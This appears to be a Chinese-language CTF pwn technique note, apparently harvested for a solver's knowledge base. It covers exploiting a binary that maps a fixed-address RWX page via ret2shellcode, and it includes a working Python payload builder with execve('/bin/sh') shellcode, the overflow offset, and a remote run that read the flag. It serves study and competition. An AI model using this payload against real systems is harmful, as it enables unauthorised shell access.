---
id: self-mmap-rwx-fixed-addr-ret2shellcode
name: 程序自己 mmap 固定地址 RWX 页：NX 不阻碍，ret2shellcode 无需泄露基址
description: 反汇编见 mmap(固定常量, 0x1000, 7, 0x22, -1, 0) 且随后 read 到该返回值时，直接 ret2shellcode：跳硬编码绝对地址，PIE/NX 均不构成阻碍，无需任何泄露。
tags: [pwn, harvested]
stage: search
domain: [pwn]
phase: expert
source: harvested
imported_at: 2026-12-04
---

# 程序自己 mmap 固定地址 RWX 页：NX 不阻碍，ret2shellcode 无需泄露基址

## 触发信号
- `main` 里出现 `mov edi, <常量>` / `mov esi, 0x1000` / `mov edx, 7` / `mov ecx, 0x22` / `mov r8d, -1` / `mov r9d, 0` + `call mmap@plt`，即 `mmap(固定地址, 0x1000, PROT_READ|WRITE|EXEC, MAP_PRIVATE|MAP_ANON, -1, 0)`。
- 紧接着 `mov [rbp-8], rax`（保存返回值），然后 `read(0, rax, 0x100)` 把用户输入写进这块内存。
- 之后还有第二处 `read(0, rbp-0x30, 0x100)` + `leave; ret` —— 溢出点。
- 团队看到 `file` 报 PIE + NX 就去找泄露链 / ROP / libc，卡在「没有输出函数能泄露地址」。

## 步骤
1. **先把 mmap 的 6 个参数逐个解码，别只看 `call mmap`**。objdump 常把立即数打成十进制：
   ```python
   print(hex(2306048))   # 0x233000  ← 第一个参数 = 请求的固定地址
   ```
   参数顺序（SysV）：`rdi=addr, rsi=length, rdx=prot, rcx=flags, r8=fd, r9=offset`。
   - `prot=7` = `PROT_READ|PROT_WRITE|PROT_EXEC` → **RWX**
   - `flags=0x22` = `MAP_PRIVATE(0x02)|MAP_ANONYMOUS(0x20)`
   - `fd=-1, offset=0` → 匿名映射
2. **判定「地址是否可预测」**：`addr` 是**硬编码立即数**（不是 `NULL` 让内核挑），且 Linux 在 `MAP_FIXED` 缺失时对非 NULL hint 通常仍返回该地址（低地址 0x233000 远低于 mmap_min_addr 冲突区、也不在 PIE 基址附近）。所以**不需要泄露**：跳转目标就是那个常量。
3. **确认 NX 与 PIE 都不构成阻碍**：
   - NX 只让**栈/堆**不可执行；这块页是程序自己 `mmap` 出来的 RWX，NX 管不到。
   - PIE 只随机化**二进制自身**的基址；`0x233000` 是绝对常量，与 PIE 无关。
   → 结论：这是 ret2shellcode，不是 ret2libc，别去构造泄露链。
4. **算溢出偏移**：`sub rsp,0x30` + `lea rax,[rbp-0x30]` + `read(...,0x100)` + `leave; ret` → 偏移 = `0x30 + 8 = 56`（缓冲区 48 字节 + saved rbp 8 字节）。
5. **两段式 payload 一次投递**（两次 `read` 从同一 stdin 顺序取，所以直接拼接）：
   ```python
   import struct
   sc = bytes.fromhex('4831f64831d25648bf2f62696e2f2f736857545f6a3b580f05')  # execve("/bin/sh",0,0)
   stage1 = sc.ljust(256, b'\x90')                       # 第 1 次 read → 0x233000
   stage2 = b'A'*56 + struct.pack('<Q', 0x233000)        # 第 2 次 read → 覆盖 ret
   payload = stage1 + stage2
   print(len(payload), len(payload.hex()))               # 320 640
   ```
   `ljust(256, b'\x90')` 是必须的：第一段 `read` 恰好消费 256 字节，不补齐会让第二段错位。
6. **shellcode 自检**（无 pwntools 时手工解码，别盲信 hex 串）：
   ```
   0x00 xor rsi,rsi ; 0x03 xor rdx,rdx ; 0x06 push rsi ; 0x07 movabs rdi,0x68732f2f6e69622f
   0x11 push rdi ; 0x12 push rsp ; 0x13 pop rdi ; 0x14 push 59 ; 0x16 pop rax ; 0x17 syscall
   ```
   共 25 字节，`0x68732f2f6e69622f` 小端即 `//bin/sh`。
7. **投递后追加命令**：shellcode 起的是交互式 shell，payload 末尾直接接 `\n<命令>\n`，一次发送省往返。

## 证据
- 反汇编（本次实测）：`870: bf 00 30 23 00 mov edi,2306048`（=0x233000）、`866: ba 07 00 00 00 mov edx,7`、`861: b9 22 00 00 00 mov ecx,0x22`、`86b: be 00 10 00 00 mov esi,0x1000`、`875: call mmap@plt`；`87a: mov [rbp-8],rax`；`88a-89b: read(0,[rbp-8],256)`；`8ac-8bd: read(0,rbp-0x30,256)`；`8d3: leave; 8d4: ret`。
- 保护：`ET_DYN` + `DT_FLAGS_1` 含 PIE 位；GNU_STACK `p_flags=6`（RW，无 X）；无 `__stack_chk_fail`。
- 偏移自检：`0x30+8 = 56`；payload 320 字节，`payload[256:264] = 41*8`、`payload[-8:] = 0030230000000000`（小端 0x233000）。
- 远程回显：三条提示后接 shell 输出，`ls -la` 显示目标机 flag 文件，`cat` 读出 flag。

## 坑
- **别因为 NX 开着就放弃 shellcode**：判据是「有没有一块可执行内存」，不是「NX 是否开启」。程序自己 mmap 的 RWX 页是 NX 的合法例外。
- **别因为 PIE 开着就去找泄露**：先看跳转目标是不是**立即数常量**。是常量 → 与 PIE 无关，泄露链纯属浪费预算。
- **第一段必须补齐到 read 的长度**：`read(0, buf, 0x100)` 会吃掉 256 字节，短了就把第二段的前半截吞进 shellcode 区，导致返回地址错位、崩溃在进入 shellcode 之前。
- **`mov edi, 2306048` 是十进制**：objdump 对 `mov r32, imm32` 常打十进制，`hex()` 一下再和 `0x233000` 比对，别当成无关常量跳过。
- **纯 `execve` shellcode 不需要 ret gadget 对齐**：`movaps` 崩溃只发生在跳进 glibc 函数（puts/printf/getenv）时；直接跳 shellcode 不涉及 SSE 对齐，别机械地加 `ret`。
- **shellcode 里不能有 `\n`（0x0a）**：若用 `read` 而非 `gets` 则无此限制，但若溢出点是 `gets`/`fgets`，需换不含 0x0a 的编码或改用 `read` 路径。
